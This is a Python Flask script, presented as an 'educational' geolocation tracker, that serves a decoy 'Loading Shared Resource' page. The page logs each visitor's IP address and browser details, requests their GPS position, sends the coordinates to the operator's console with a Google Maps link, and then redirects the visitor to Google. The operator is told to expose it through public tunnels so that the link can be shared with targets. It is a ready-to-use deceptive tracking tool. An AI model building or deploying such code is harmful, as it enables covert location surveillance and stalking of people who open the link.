#!/usr/bin/env python3
"""
Visitor IP & Information Tracker (Educational & Security Awareness)
Runs a local Flask web server that logs visitor public IP, User-Agent,
timestamp, and requests GPS permission via browser prompt.
"""

import os
import sys
import json
import logging
from datetime import datetime

# Suppress Flask default startup banner and logs
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

try:
    from flask import Flask, request, render_template_string, jsonify
except ImportError:
    print("[-] Flask is not installed. Installing flask...")
    os.system("pip install flask")
    from flask import Flask, request, render_template_string, jsonify

try:
    import pyfiglet
except ImportError:
    os.system("pip install pyfiglet")
    import pyfiglet

app = Flask(__name__)

# Log file to store visitor details
LOG_FILE = "visitor_logs.json"

# ANSI Colors & Styles
CYAN = "\033[96m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
MAGENTA = "\033[95m"
RED = "\033[91m"
BLUE = "\033[94m"
WHITE = "\033[97m"
RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"

def print_banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"\n{RED}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{RED}┃{RESET} {BOLD}{YELLOW} [!] WARNING: FOR EDUCATIONAL & AUTHORIZED TESTING ONLY{RESET} {RED}┃{RESET}")
    print(f"{RED}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")

    try:
        banner = pyfiglet.figlet_format("GEO TRACKER", font="slant")
        print(CYAN + BOLD + banner + RESET)
    except Exception:
        print(CYAN + BOLD + "=== GEO TRACKER ===" + RESET)
    
    print(MAGENTA + "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓" + RESET)
    print(f"{MAGENTA}┃{RESET} {GREEN}Visitor IP & Geolocation Tracker v2.5{RESET}                     {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┃{RESET} {YELLOW}Advanced Security Awareness & Intelligence Tool{RESET}           {MAGENTA}┃{RESET}")
    print(MAGENTA + "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")

def log_visitor(data):
    logs = []
    if os.path.exists(LOG_FILE):
        try:
            with open(LOG_FILE, "r") as f:
                logs = json.load(f)
        except:
            logs = []
    logs.append(data)
    with open(LOG_FILE, "w") as f:
        json.dump(logs, f, indent=4)

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Loading Content...</title>
    <style>
        body { font-family: Arial, sans-serif; text-align: center; padding-top: 50px; background: #f4f4f9; color: #333; }
        .card { max-width: 400px; margin: 0 auto; background: white; padding: 30px; border-radius: 8px; box-shadow: 0 4px 10px rgba(0,0,0,0.1); }
        h2 { color: #007bff; }
        p { color: #666; }
        .spinner { border: 4px solid #f3f3f3; border-top: 4px solid #007bff; border-radius: 50%; width: 40px; height: 40px; animation: spin 1s linear infinite; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body>
    <div class="card">
        <h2>Loading Shared Resource...</h2>
        <div class="spinner"></div>
        <p>Please wait while content is being verified.</p>
    </div>

    <script>
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
                function(position) {
                    const lat = position.coords.latitude;
                    const lon = position.coords.longitude;
                    const acc = position.coords.accuracy;
                    
                    fetch('/report-location', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ latitude: lat, longitude: lon, accuracy: acc })
                    }).then(() => {
                        window.location.href = "https://www.google.com";
                    });
                },
                function(error) {
                    fetch('/report-location', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ error: error.message })
                    }).then(() => {
                        window.location.href = "https://www.google.com";
                    });
                },
                { timeout: 10000, maximumAge: 0 }
            );
        } else {
            window.location.href = "https://www.google.com";
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent')
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    visitor_info = {
        "timestamp": timestamp,
        "ip": ip,
        "user_agent": user_agent,
        "latitude": None,
        "longitude": None,
        "accuracy": None,
        "note": "Initial visit logged"
    }
    log_visitor(visitor_info)
    
    print(f"\n{CYAN}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{CYAN}┃{RESET} {BOLD}{YELLOW} [+] NEW VISITOR CONNECTION DETECTED{RESET}                     {CYAN}┃{RESET}")
    print(f"{CYAN}┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┫{RESET}")
    print(f"{CYAN}┃{RESET} {GREEN}[1] Timestamp:{RESET} {WHITE}{timestamp:<42}{RESET} {CYAN}┃{RESET}")
    print(f"{CYAN}┃{RESET} {GREEN}[2] IP Address:{RESET} {WHITE}{ip:<43}{RESET} {CYAN}┃{RESET}")
    print(f"{CYAN}┃{RESET} {GREEN}[3] User Agent:{RESET} {WHITE}{user_agent[:42]:<42}{RESET} {CYAN}┃{RESET}")
    print(f"{CYAN}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")
    
    return render_template_string(HTML_TEMPLATE)

@app.route('/report-location', methods=['POST'])
def report_location():
    data = request.get_json() or {}
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    lat = data.get("latitude")
    lon = data.get("longitude")
    acc = data.get("accuracy")
    err = data.get("error")
    
    record = {
        "timestamp": timestamp,
        "ip": ip,
        "latitude": lat,
        "longitude": lon,
        "accuracy": acc,
        "error": err
    }
    log_visitor(record)
    
    print(f"\n{MAGENTA}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{MAGENTA}┃{RESET} {BOLD}{GREEN} [+] GEOLOCATION DATA RECEIVED{RESET}                          {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┫{RESET}")
    print(f"{MAGENTA}┃{RESET} {YELLOW}[1] IP Address:{RESET}  {WHITE}{ip:<42}{RESET} {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┃{RESET} {YELLOW}[2] Latitude:  {RESET}  {WHITE}{str(lat):<42}{RESET} {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┃{RESET} {YELLOW}[3] Longitude: {RESET}  {WHITE}{str(lon):<42}{RESET} {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┃{RESET} {YELLOW}[4] Accuracy:  {RESET}  {WHITE}{str(acc) + ' meters' if acc else 'N/A':<42}{RESET} {MAGENTA}┃{RESET}")
    if err:
        print(f"{MAGENTA}┃{RESET} {RED}    Error:     {RESET}  {WHITE}{str(err):<42}{RESET} {MAGENTA}┃{RESET}")
    else:
        maps_link = f"https://maps.google.com/?q={lat},{lon}" if lat and lon else "N/A"
        print(f"{MAGENTA}┃{RESET} {YELLOW}[5] Google Maps:{RESET} {WHITE}{maps_link[:41]:<41}{RESET} {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}\n")
    
    return jsonify({"status": "received"})

if __name__ == '__main__':
    print_banner()
    print(f"\n{BLUE}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{BLUE}┃{RESET} {BOLD}{CYAN} [*] URL & ACCESS SECTION{RESET}                                   {BLUE}┃{RESET}")
    print(f"{BLUE}┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┫{RESET}")
    print(f"{BLUE}┃{RESET} {GREEN}[1] Local Address:  {RESET} {CYAN}http://localhost:5000{RESET}                   {BLUE}┃{RESET}")
    print(f"{BLUE}┃{RESET} {GREEN}[2] Network Access: {RESET} {CYAN}http://0.0.0.0:5000{RESET}                    {BLUE}┃{RESET}")
    print(f"{BLUE}┃{RESET} {GREEN}[3] Online Tunnel:  {RESET} {YELLOW}Use Serveo / Cloudflare Tunnels{RESET}      {BLUE}┃{RESET}")
    print(f"{BLUE}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")
    
    print(f"\n{BLUE}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{BLUE}┃{RESET} {BOLD}{CYAN} [*] SERVER STATUS & OPTIONS{RESET}                            {BLUE}┃{RESET}")
    print(f"{BLUE}┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┫{RESET}")
    print(f"{BLUE}┃{RESET} {GREEN}[1] Status:         {RESET} {GREEN}Running & Waiting for Connections...{RESET} {BLUE}┃{RESET}")
    print(f"{BLUE}┃{RESET} {GREEN}[2] Log File:       {RESET} {YELLOW}visitor_logs.json{RESET}                   {BLUE}┃{RESET}")
    print(f"{BLUE}┃{RESET} {GREEN}[3] Exit Option:    {RESET} {RED}Press Ctrl + C to stop server{RESET}        {BLUE}┃{RESET}")
    print(f"{BLUE}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}\n")
    
    app.run(host='0.0.0.0', port=5000, debug=False)
